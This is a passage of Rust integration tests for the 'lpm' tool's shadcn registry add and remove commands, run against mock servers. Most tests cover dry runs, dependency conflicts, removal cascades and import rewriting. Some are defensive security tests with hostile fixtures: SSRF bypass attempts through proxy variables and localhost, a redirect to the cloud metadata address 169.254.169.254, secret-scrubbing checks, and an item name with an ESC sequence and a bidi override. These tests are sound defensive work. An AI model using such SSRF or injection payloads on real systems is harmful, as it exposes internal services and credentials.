        String::from_utf8_lossy(&bad_cfg.stderr)
    );

    // Part B & C: `./ui/dotbtn.tsx` works in both dry-run and real add; dry-run reports
    // `--force` overwrite on unmanaged byte-identical file AND `dependencies_removed` on update.
    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));
    project.write_file("src/components/ui/dotbtn.tsx", "export const DotBtn = 1;\n");

    let dotbtn_url = format!("{}/r/dotbtn.json", shadcn_server.uri());
    let dry_force = lpm_with_registry(&project, &npm_mock.url())
        .args([
            "add",
            &dotbtn_url,
            "--force",
            "--yes",
            "--dry-run",
            "--no-skills",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(
        dry_force.status.success(),
        "{}",
        String::from_utf8_lossy(&dry_force.stderr)
    );
    let dry_force_json: serde_json::Value = serde_json::from_slice(&dry_force.stdout).unwrap();
    assert_eq!(dry_force_json["files"][0]["action"], "overwrite");

    // Real install (consumes 2nd of 2 v1 mocks).
    lpm_with_registry(&project, &npm_mock.url())
        .args(["add", &dotbtn_url, "--force", "--yes", "--no-skills"])
        .assert()
        .success();

    // Dry-run against v2 (drops `drop-me`) must report `dependencies_removed`.
    let dry_update = lpm_with_registry(&project, &npm_mock.url())
        .args([
            "add",
            &dotbtn_url,
            "--yes",
            "--dry-run",
            "--no-skills",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(dry_update.status.success());
    let dry_update_json: serde_json::Value = serde_json::from_slice(&dry_update.stdout).unwrap();
    let removed = dry_update_json["dependencies_removed"].as_array().unwrap();
    assert!(
        removed.iter().any(|d| d["name"] == "drop-me"),
        "dry-run must report dropped owned dependency: {dry_update_json}"
    );

    // Part D: conflicting explicit dependency versions across graph fail explicitly
    // when dependency installation is enabled, while `--no-install-deps` provides an escape hatch.
    let conflict = lpm_with_registry(&project, &npm_mock.url())
        .args([
            "add",
            &format!("{}/r/conflict-parent.json", shadcn_server.uri()),
            "--yes",
            "--dry-run",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!conflict.status.success());
    assert!(
        String::from_utf8_lossy(&conflict.stderr).contains("conflicting version specs"),
        "{}",
        String::from_utf8_lossy(&conflict.stderr)
    );
    lpm_with_registry(&project, &npm_mock.url())
        .args([
            "add",
            &format!("{}/r/conflict-parent.json", shadcn_server.uri()),
            "--yes",
            "--dry-run",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
}

#[tokio::test]
async fn shadcn_retained_edited_parent_releases_required_by_and_pending_release_blocks_fetch() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/button.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "files": [{
                "path": "ui/button.tsx",
                "type": "registry:ui",
                "content": "export const Button = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/card.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card",
            "type": "registry:ui",
            "registryDependencies": [format!("{}/r/button.json", shadcn_server.uri())],
            "files": [{
                "path": "ui/card.tsx",
                "type": "registry:ui",
                "content": "export const Card = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    // Part A: removing a locally edited parent retains its edited file, leaves button on disk,
    // and releases `requiredBy` so button can be removed afterwards.
    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));
    let card_url = format!("{}/r/card.json", shadcn_server.uri());
    let button_url = format!("{}/r/button.json", shadcn_server.uri());
    lpm(&project)
        .args([
            "add",
            &card_url,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    project.write_file(
        "src/components/ui/card.tsx",
        "export const Card = () => 'user-edit';\n",
    );

    lpm(&project).args(["remove", &card_url]).assert().success();
    assert!(project.file_exists("src/components/ui/card.tsx"));
    assert!(project.file_exists("src/components/ui/button.tsx"));

    // Button is no longer deadlocked and can now be removed cleanly.
    lpm(&project)
        .args(["remove", &button_url])
        .assert()
        .success();
    assert!(!project.file_exists("src/components/ui/button.tsx"));

    // Part B: pending release-apply journal blocks real shadcn add BEFORE any network fetch.
    let guarded_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/never.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "never",
            "type": "registry:ui",
            "files": []
        })))
        .mount(&guarded_server)
        .await;
    let guarded_project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    guarded_project.write_file(".lpm/release-apply/journal.json", "{}");
    let blocked = lpm(&guarded_project)
        .args([
            "add",
            &format!("{}/r/never.json", guarded_server.uri()),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!blocked.status.success());
    assert!(
        guarded_server.received_requests().await.unwrap().is_empty(),
        "pending release transaction must abort before fetching shadcn registry items"
    );
}

#[tokio::test]
async fn shadcn_large_distinct_namespace_block_dry_run_stays_fast() {
    let shadcn_server = MockServer::start().await;
    let files: Vec<serde_json::Value> = (0..150)
        .map(|i| {
            json!({
                "path": format!("registry/ns{i}/ui/comp-{i}.tsx"),
                "type": "registry:ui",
                "content": format!(
                    "import {{ cn }} from \"@/lib/utils\";\nimport {{ C0 }} from \"@/registry/ns0/ui/comp-0\";\nexport const C{i} = () => [cn(\"x\"), C0];\n"
                )
            })
        })
        .collect();
    Mock::given(method("GET"))
        .and(path("/r/big-block.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "big-block",
            "type": "registry:block",
            "files": files
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));

    let started = std::time::Instant::now();
    let out = lpm(&project)
        .args([
            "add",
            &format!("{}/r/big-block.json", shadcn_server.uri()),
            "--yes",
            "--dry-run",
            "--no-install-deps",
            "--no-skills",
            "--json",
        ])
        .output()
        .unwrap();
    let elapsed = started.elapsed();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let body: serde_json::Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(body["files"].as_array().unwrap().len(), 150);
    assert!(
        elapsed < std::time::Duration::from_secs(10),
        "150-file distinct-namespace block dry-run took too long: {elapsed:?}"
    );
}

#[tokio::test]
async fn shadcn_proxy_env_and_https_localhost_cannot_bypass_ssrf_guard() {
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let connections = Arc::new(AtomicUsize::new(0));
    let conn_counter = Arc::clone(&connections);
    let accept_task = tokio::spawn(async move {
        while let Ok((_stream, _)) = listener.accept().await {
            conn_counter.fetch_add(1, Ordering::SeqCst);
        }
    });

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    let target = format!("https://localhost:{port}/r/secret.json");

    for envs in [
        vec![("HTTP_PROXY", "http://localhost:9999")],
        vec![
            ("LPM_SESSION_PROXY", "direct"),
            ("HTTPS_PROXY", "http://localhost:9999"),
        ],
        vec![
            ("HTTPS_PROXY", "http://localhost:9999"),
            ("NO_PROXY", "localhost,127.0.0.1"),
        ],
    ] {
        let mut cmd = lpm(&project);
        for (k, v) in &envs {
            cmd.env(k, v);
        }
        let out = cmd
            .args([
                "add",
                &target,
                "--yes",
                "--dry-run",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(!out.status.success(), "must refuse {target} under {envs:?}");
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(
            stderr.contains("private or non-global address"),
            "expected SSRF refusal under {envs:?}, got: {stderr}"
        );
    }
    accept_task.abort();
    assert_eq!(
        connections.load(Ordering::SeqCst),
        0,
        "loopback TCP listener must receive zero connections"
    );
}

#[tokio::test]
async fn shadcn_path_secret_scrubs_lowercase_percent_caret_backslash_question_and_redirect_errors()
{
    let shadcn_server = MockServer::start().await;

    // 1. Lowercase hex redirect echo (`%7b`/`%7d`) + caret (`%5e`) + backslash + `?` in secret.
    Mock::given(method("GET"))
        .and(path("/vault/p%5Ess+w0rd/a.json"))
        .respond_with(
            ResponseTemplate::new(302).insert_header("location", "/vault/p%5ess+w0rd/final-a.json"),
        )
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/vault/p%5ess+w0rd/final-a.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "a",
            "type": "registry:ui",
            "files": [{
                "path": "ui/a.tsx",
                "type": "registry:ui",
                "content": "export const A = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/vault/back%5Cslash+1/b.json"))
        .respond_with(
            ResponseTemplate::new(302)
                .insert_header("location", "/vault/back/slash+1/final-b.json"),
        )
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/vault/back/slash+1/final-b.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "b",
            "type": "registry:ui",
            "files": [{
                "path": "ui/b.tsx",
                "type": "registry:ui",
                "content": "export const B = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/vault/mysecret%3Fextra=1/c.json"))
        .respond_with(ResponseTemplate::new(302).insert_header(
            "location",
            "https://169.254.169.254/vault/mysecret%3fextra=1/x.json",
        ))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({
            "@priv": format!("{}/vault/${{PRIV_TOK}}/{{name}}.json", shadcn_server.uri())
        }),
    );
    let port = shadcn_server.address().port();
    let allow_flag = format!("127.0.0.1:{port}:PRIV_TOK");

    // Case A: caret with lowercase %5e redirect echo.
    let out_a = lpm(&project)
        .env("PRIV_TOK", "p^ss+w0rd")
        .args([
            "add",
            "@priv/a",
            "--allow-registry-env",
            &allow_flag,
            "--yes",
            "--no-install-deps",
            "--no-skills",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(
        out_a.status.success(),
        "{}",
        String::from_utf8_lossy(&out_a.stderr)
    );
    let sources_a = project.read_file("lpm-sources.json");
    assert!(!sources_a.contains("p%5ess+w0rd"), "{sources_a}");
    assert!(!sources_a.contains("p^ss+w0rd"), "{sources_a}");

    // Case B: backslash converted to slash by redirect target.
    let out_b = lpm(&project)
        .env("PRIV_TOK", "back\\slash+1")
        .args([
            "add",
            "@priv/b",
            "--allow-registry-env",
            &allow_flag,
            "--yes",
            "--no-install-deps",
            "--no-skills",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(
        out_b.status.success(),
        "{}",
        String::from_utf8_lossy(&out_b.stderr)
    );
    let sources_b = project.read_file("lpm-sources.json");
    assert!(!sources_b.contains("back/slash+1"), "{sources_b}");
    assert!(!sources_b.contains("back\\slash+1"), "{sources_b}");

    // Case C: `?` inside path secret + redirect to non-global IP scrubbed in error message.
    let out_c = lpm(&project)
        .env("PRIV_TOK", "mysecret?extra=1")
        .args([
            "add",
            "@priv/c",
            "--allow-registry-env",
            &allow_flag,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!out_c.status.success());
    let stderr_c = String::from_utf8_lossy(&out_c.stderr);
    assert!(
        !stderr_c.contains("mysecret"),
        "secret leaked in redirect error: {stderr_c}"
    );
}

#[tokio::test]
async fn shadcn_remove_fragment_and_query_never_deletes_unrelated_base_and_supports_arbitrary_query()
 {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/api"))
        .and(query_param("name", "card"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card",
            "type": "registry:ui",
            "files": [{
                "path": "ui/card.tsx",
                "type": "registry:ui",
                "content": "export const Card = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/api"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "base",
            "type": "registry:ui",
            "files": [{
                "path": "ui/base.tsx",
                "type": "registry:ui",
                "content": "export const Base = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/download"))
        .and(query_param("version", "1"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card-dl",
            "type": "registry:ui",
            "files": [{
                "path": "ui/card-dl.tsx",
                "type": "registry:ui",
                "content": "export const CardDl = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/button.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "files": [{
                "path": "ui/button.tsx",
                "type": "registry:ui",
                "content": "export const Button = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/bad-name.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "evil\u{001b}[31m\u{202e}name",
            "type": "registry:ui",
            "files": []
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));

    let api_base = format!("{}/api", shadcn_server.uri());
    lpm(&project)
        .args([
            "add",
            &api_base,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args([
            "add",
            &format!("{api_base}?name=card"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();

    // Removing /api#card TWICE must NEVER delete /api.
    lpm(&project)
        .args(["remove", &format!("{api_base}#card")])
        .assert()
        .success();
    lpm(&project)
        .args(["remove", &format!("{api_base}#card")])
        .assert()
        .success();
    // Removing /api?name=card after it's gone must ALSO NEVER delete /api.
    lpm(&project)
        .args(["remove", &format!("{api_base}?name=card")])
        .assert()
        .success();
    assert!(!project.file_exists("src/components/ui/card.tsx"));
    assert!(
        project.file_exists("src/components/ui/base.tsx"),
        "base /api item must survive repeated removal of /api#card and /api?name=card"
    );

    // /download?version=1 can be removed by its original URL.
    let dl_url = format!("{}/download?version=1", shadcn_server.uri());
    lpm(&project)
        .args(["add", &dl_url, "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    assert!(project.file_exists("src/components/ui/card-dl.tsx"));
    lpm(&project).args(["remove", &dl_url]).assert().success();
    assert!(!project.file_exists("src/components/ui/card-dl.tsx"));

    // Matching-stem `.json?token=1` and `.json` share the same persisted key.
    let btn_base = format!("{}/r/button.json", shadcn_server.uri());
    lpm(&project)
        .args([
            "add",
            &format!("{btn_base}?token=tok1"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args([
            "add",
            &btn_base,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let sources: serde_json::Value =
        serde_json::from_str(&project.read_file("lpm-sources.json")).unwrap();
    assert!(sources["packages"].get(&btn_base).is_some());
    assert!(
        sources["packages"]
            .get(format!("{btn_base}#button"))
            .is_none()
    );

    // Invalid item.name with ESC / bidi override is refused.
    let bad = lpm(&project)
        .args([
            "add",
            &format!("{}/r/bad-name.json", shadcn_server.uri()),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!bad.status.success());
}

#[tokio::test]
async fn shadcn_case_only_filename_update_preserves_and_renames_file_on_disk() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/widget.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "widget",
            "type": "registry:ui",
            "files": [{
                "path": "ui/widget.tsx",
                "type": "registry:ui",
                "content": "export const Widget = 1;\n"
            }]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/widget.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "widget",
            "type": "registry:ui",
            "files": [{
                "path": "ui/Widget.tsx",
                "type": "registry:ui",
                "content": "export const Widget = 1;\n"
            }]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/widget.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "widget",
            "type": "registry:ui",
            "files": [{
                "path": "ui/WIDGET.tsx",
                "type": "registry:ui",
                "content": "export const Widget = 2;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));
    let url = format!("{}/r/widget.json", shadcn_server.uri());

    // v1: ui/widget.tsx
    lpm(&project)
        .args(["add", &url, "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    assert_eq!(
        project.read_file("src/components/ui/widget.tsx"),
        "export const Widget = 1;\n"
    );

    // v2: case-only rename with identical content (`ui/Widget.tsx`) must NOT delete the file.
    lpm(&project)
        .args(["add", &url, "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    assert_eq!(
        project.read_file("src/components/ui/Widget.tsx"),
        "export const Widget = 1;\n"
    );

    // v3: case-only rename with modified content (`ui/WIDGET.tsx`) updates cleanly.
    lpm(&project)
        .args(["add", &url, "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    assert_eq!(
        project.read_file("src/components/ui/WIDGET.tsx"),
        "export const Widget = 2;\n"
    );
}

#[tokio::test]
async fn shadcn_second_parent_with_custom_path_preserves_shared_transitive_dependency_location() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/button.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "files": [{
                "path": "ui/button.tsx",
                "type": "registry:ui",
                "content": "export const Button = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/dialog.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "dialog",
            "type": "registry:ui",
            "registryDependencies": ["@t/button"],
            "files": [{
                "path": "ui/dialog.tsx",
                "type": "registry:ui",
                "content": "import { Button } from \"@/components/ui/button\";\nexport const Dialog = () => Button();\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/card.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card",
            "type": "registry:ui",
            "registryDependencies": ["@t/button"],
            "files": [{
                "path": "ui/card.tsx",
                "type": "registry:ui",
                "content": "import { Button } from \"@/components/ui/button\";\nexport const Card = () => Button();\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );

    // 1. Install dialog at default paths.
    lpm(&project)
        .args([
            "add",
            "@t/dialog",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(project.file_exists("src/components/ui/button.tsx"));

    // 2. Install card with --path custom-ui: button must stay at src/components/ui/button.tsx!
    lpm(&project)
        .args([
            "add",
            "@t/card",
            "--path",
            "custom-ui",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(
        project.file_exists("src/components/ui/button.tsx"),
        "shared transitive button must not be moved away from existing dependent dialog"
    );
    assert!(!project.file_exists("custom-ui/button.tsx"));
    assert!(
        project
            .read_file("custom-ui/card.tsx")
            .contains(r#"from "~/components/ui/button""#)
    );

    // 3. Removing card leaves dialog and button intact.
    lpm(&project).args(["remove", "@t/card"]).assert().success();
    assert!(project.file_exists("src/components/ui/button.tsx"));
    assert!(project.file_exists("src/components/ui/dialog.tsx"));
}

#[tokio::test]
async fn shadcn_diamond_cascade_preserves_shared_dependency_when_edited_branch_is_retained() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/shared.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "shared",
            "type": "registry:ui",
            "files": [{
                "path": "ui/shared.tsx",
                "type": "registry:ui",
                "content": "export const Shared = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    for branch in ["a", "b"] {
        Mock::given(method("GET"))
            .and(path(format!("/r/{branch}.json")))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": branch,
                "type": "registry:ui",
                "registryDependencies": ["@t/shared"],
                "files": [{
                    "path": format!("ui/{branch}.tsx"),
                    "type": "registry:ui",
                    "content": format!("export const {branch} = 1;\n")
                }]
            })))
            .mount(&shadcn_server)
            .await;
    }
    Mock::given(method("GET"))
        .and(path("/r/root.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "root",
            "type": "registry:ui",
            "registryDependencies": ["@t/a", "@t/b"],
            "files": [{
                "path": "ui/root.tsx",
                "type": "registry:ui",
                "content": "export const Root = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    // Test BOTH edited-a (first sibling) and edited-b (second sibling) orders.
    for edited_branch in ["a", "b"] {
        let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &project,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        lpm(&project)
            .args([
                "add",
                "@t/root",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        project.write_file(
            &format!("src/components/ui/{edited_branch}.tsx"),
            "export const edited = true;\n",
        );

        lpm(&project).args(["remove", "@t/root"]).assert().success();
        assert!(project.file_exists(&format!("src/components/ui/{edited_branch}.tsx")));
        assert!(
            project.file_exists("src/components/ui/shared.tsx"),
            "shared dependency must be preserved when edited branch '{edited_branch}' is retained"
        );
    }
}

#[tokio::test]
async fn shadcn_import_rewriting_verifies_slot_aliases_custom_namespaces_and_flat_custom_path() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/btn.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "btn",
            "type": "registry:ui",
            "files": [{
                "path": "btn.tsx",
                "type": "registry:ui",
                "content": "export const Btn = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/card.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card",
            "type": "registry:ui",
            "registryDependencies": [format!("{}/r/btn.json", shadcn_server.uri())],
            "files": [{
                "path": "src/components/ui/card.tsx",
                "type": "registry:ui",
                "content": "import { Btn } from \"@/components/ui/btn\";\nimport { cn } from \"@/registry/magicui/lib/utils\";\nimport { Other } from \"@/registry/magicui/ui/other\";\nexport const Card = () => [Btn, cn, Other];\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    // Part A: `lpm.toml` `[add.paths] ui = "src/widgets"` with `@/* -> ./*` must emit `@/src/widgets/btn`.
    let project_a = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    project_a.write_file(
        "tsconfig.json",
        r#"{"compilerOptions":{"paths":{"@/*":["./*"]}}}"#,
    );
    project_a.write_file("lpm.toml", "[add.paths]\nui = \"src/widgets\"\n");
    lpm(&project_a)
        .args([
            "add",
            &format!("{}/r/card.json", shadcn_server.uri()),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let card_a = project_a.read_file("src/widgets/card.tsx");
    assert!(
        card_a.contains(r#"from "@/src/widgets/btn""#),
        "verified slot alias should fall through to wildcard root @/src/widgets/btn, got: {card_a}"
    );

    // Part B & C: flat `btn.tsx` under `--path custom-ui` outside `~/* -> ./src/*` rewrites to `./btn`,
    // AND third-party `@/registry/magicui/...` rewrites cleanly in O(1).
    let project_b = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project_b, json!({}));
    lpm(&project_b)
        .args([
            "add",
            &format!("{}/r/card.json", shadcn_server.uri()),
            "--path",
            "custom-ui",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let card_b = project_b.read_file("custom-ui/card.tsx");
    assert!(
        card_b.contains(r#"from "./btn""#),
        "flat registry:ui file under custom --path should rewrite to ./btn, got: {card_b}"
    );
    assert!(
        card_b.contains(r#"from "~/lib/utils""#),
        "third-party @/registry/magicui/lib/utils should rewrite to ~/lib/utils, got: {card_b}"
    );
    assert!(
        card_b.contains(r#"from "~/components/ui/other""#),
        "third-party @/registry/magicui/ui/other should rewrite to ~/components/ui/other, got: {card_b}"
    );
}

#[tokio::test]
async fn shadcn_dependency_merging_handles_compatible_ranges_intra_item_conflicts_and_dry_run_symlink()
 {
    let shadcn_server = MockServer::start().await;
    // Compatible ranges across parent (`^3.23.0`) and child (`^3.24.0`).
    Mock::given(method("GET"))
        .and(path("/r/compat-child.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "compat-child",
            "type": "registry:ui",
            "dependencies": ["zod@^3.24.0"],
            "files": []
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/compat-parent.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "compat-parent",
            "type": "registry:ui",
            "dependencies": ["zod@^3.23.0"],
            "registryDependencies": [format!("{}/r/compat-child.json", shadcn_server.uri())],
            "files": []
        })))
        .mount(&shadcn_server)
        .await;

    // Intra-item conflicting explicit versions (`foo@1.0.0` vs `foo@2.0.0`).
    Mock::given(method("GET"))
        .and(path("/r/intra-conflict.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "intra-conflict",
            "type": "registry:ui",
            "dependencies": ["foo@1.0.0", "foo@2.0.0"],
            "files": []
        })))
        .mount(&shadcn_server)
        .await;

    // Item whose v2 drops `ui/stale.tsx` so we can replace it with a symlink before dry-run.
    Mock::given(method("GET"))
        .and(path("/r/sym-item.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "sym-item",
            "type": "registry:ui",
            "files": [
                { "path": "ui/keep.tsx", "type": "registry:ui", "content": "export const K = 1;\n" },
                { "path": "ui/stale.tsx", "type": "registry:ui", "content": "export const S = 1;\n" }
            ]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/sym-item.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "sym-item",
            "type": "registry:ui",
            "files": [
                { "path": "ui/keep.tsx", "type": "registry:ui", "content": "export const K = 2;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));

    // Compatible semver ranges pass dry-run without conflict error.
    lpm(&project)
        .args([
            "add",
            &format!("{}/r/compat-parent.json", shadcn_server.uri()),
            "--yes",
            "--dry-run",
            "--no-skills",
        ])
        .assert()
        .success();

    // Intra-item conflicting explicit versions fail dry-run.
    let intra = lpm(&project)
        .args([
            "add",
            &format!("{}/r/intra-conflict.json", shadcn_server.uri()),
            "--yes",
            "--dry-run",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!intra.status.success());
    assert!(
        String::from_utf8_lossy(&intra.stderr).contains("conflicting version specs"),
        "{}",
        String::from_utf8_lossy(&intra.stderr)
    );

    // Dry-run stale-file inspection must not follow a symlink at a stale path.
    #[cfg(unix)]
    {
        let sym_url = format!("{}/r/sym-item.json", shadcn_server.uri());
        lpm(&project)
            .args(["add", &sym_url, "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();
        let stale_path = project.path().join("src/components/ui/stale.tsx");
        std::fs::remove_file(&stale_path).unwrap();
        // Point symlink at a directory so following it with `digest_file` would fail with EISDIR.
        std::os::unix::fs::symlink(project.path(), &stale_path).unwrap();

        let dry = lpm(&project)
            .args([
                "add",
                &sym_url,
                "--yes",
                "--dry-run",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(
            !dry.status.success(),
            "symlink at stale path must be refused"
        );
        let stderr = String::from_utf8_lossy(&dry.stderr);
        assert!(
            stderr.contains("not a regular file"),
            "expected non-regular file refusal, got: {stderr}"
        );
    }
}

#[tokio::test]
async fn shadcn_raw_response_byte_cap_and_duplicate_registry_dependencies_stay_bounded() {
    let shadcn_server = MockServer::start().await;

    // 1. 7 items × ~4.2 MiB of CSS metadata (0 files) must trigger total raw response byte cap (25 MiB).
    let css_pad = "x".repeat(4_200_000);
    let children: Vec<String> = (0..7)
        .map(|i| format!("{}/r/fat-{i}.json", shadcn_server.uri()))
        .collect();
    Mock::given(method("GET"))
        .and(path("/r/fat-root.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "fat-root",
            "type": "registry:ui",
            "registryDependencies": children,
            "files": []
        })))
        .mount(&shadcn_server)
        .await;
    for i in 0..7 {
        Mock::given(method("GET"))
            .and(path(format!("/r/fat-{i}.json")))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": format!("fat-{i}"),
                "type": "registry:ui",
                "docs": css_pad,
                "files": []
            })))
            .mount(&shadcn_server)
            .await;
    }

    // 2. Duplicate registryDependencies (200 copies of same dep) deduplicate cleanly.
    Mock::given(method("GET"))
        .and(path("/r/dup-leaf.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "dup-leaf",
            "type": "registry:ui",
            "files": [{
